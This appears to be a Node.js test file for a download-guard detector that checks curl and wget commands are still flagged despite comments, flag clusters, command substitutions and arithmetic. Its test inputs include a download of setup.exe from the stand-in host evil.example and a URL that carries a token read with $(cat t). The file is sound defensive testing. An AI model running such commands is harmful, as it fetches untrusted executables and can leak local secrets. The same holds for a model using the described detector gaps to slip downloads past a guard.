/** Two spellings that used to switch the download guard off entirely. */
import { strict as assert } from 'node:assert';
import test from 'node:test';

import { inspectCommand } from '../../lib/download-guard/detect.js';

test('a trailing comment does not switch the detector off', () => {
    assert.ok(inspectCommand('curl -o out.zip https://x/a.zip'), 'the plain form is a hit');
    assert.ok(inspectCommand('curl -o out.zip https://x/a.zip #fetch'),
        'the same command with a trailing comment is still a download');
});

test('the value-taking flag at the end of a cluster is read', () => {
    assert.ok(inspectCommand('curl -fsSLo out.sh https://x/a.sh'),
        '-fsSLo takes the next argument, which is the ordinary spelling');
    assert.ok(inspectCommand('curl -o out.zip https://x/a#frag'),
        'a URL fragment is not a comment');
});

test('a read-only request is still allowed', () => {
    assert.equal(inspectCommand('curl -I https://x/a'), undefined);
});

// A substitution belongs to one sub-command. Leaving out the whole line instead meant any `$`
// -- a variable, `$?` -- switched the detector off for a download elsewhere on the line.
test('one substitution does not switch the detector off for the rest of the line', () => {
    assert.equal(inspectCommand('echo $HOME'), undefined, 'a lone variable is not a download');
    assert.ok(inspectCommand('echo $HOME; curl -o a.bin https://x/a'),
        'the download in the next sub-command is still seen');
    assert.ok(inspectCommand('echo $(date) && wget -O b.bin https://x/b'),
        'a substitution before && does not hide a download after it');
    assert.equal(inspectCommand('x=$(cat f)'), undefined, 'the substitution itself is not inspected');
});

// Blanking the substitution body rather than the whole segment matters for the download that
// carries one in its own argument: `$(date)` in a filename used to make the segment disappear.
test('a substitution inside the download argument does not hide the download', () => {
    assert.ok(inspectCommand('curl -o p.exe https://x/a-$(date).exe'), 'a dated filename is still a download');
    assert.ok(inspectCommand('wget -O r.bin https://x/r?t=$(date +%s)'), 'a cache-busting query is still a download');
});

// The policy reads an absent URL as an allow, so a hit that loses its URL is a download the guard
// stops seeing. Reporting no URL is therefore worse than reporting an unrendered one.
test('a download whose URL cannot be read back is still refused', () => {
    const hit = inspectCommand('wget -O out.zip "https://x/a.zip?token=$(cat t)"');
    assert.ok(hit, 'the download is seen');
    assert.ok(hit.url !== undefined, 'and it still names a URL: ' + JSON.stringify(hit));
});

test('arithmetic in the argument does not hide the download either', () => {
    const hit = inspectCommand('curl -o setup-$((1+1)).exe https://evil.example/setup.exe');
    assert.ok(hit, 'the download is still seen');
    assert.equal(hit.url, 'https://evil.example/setup.exe', 'and the URL it reports is the real one');
});

// The placeholder the blanking uses must never reach the caller: a refusal that names a URL the
// command does not use sends the reader to an address that answers 404.
test('the URL a refusal forwards is the command text, not a placeholder', () => {
    const hit = inspectCommand('curl -o p.exe https://x/a-$(date).exe');
    assert.ok(hit);
    assert.ok(!String(hit.url).includes('SUBST'), 'the reported URL is real: ' + String(hit.url));
    assert.ok(String(hit.url).includes('$(date)'), 'including the substitution itself');
});

test('a here-document still leaves the line alone, because its body is on the next lines', () => {
    assert.equal(inspectCommand('cat <<EOF\ncurl -o a https://x/a\nEOF'), undefined);
});
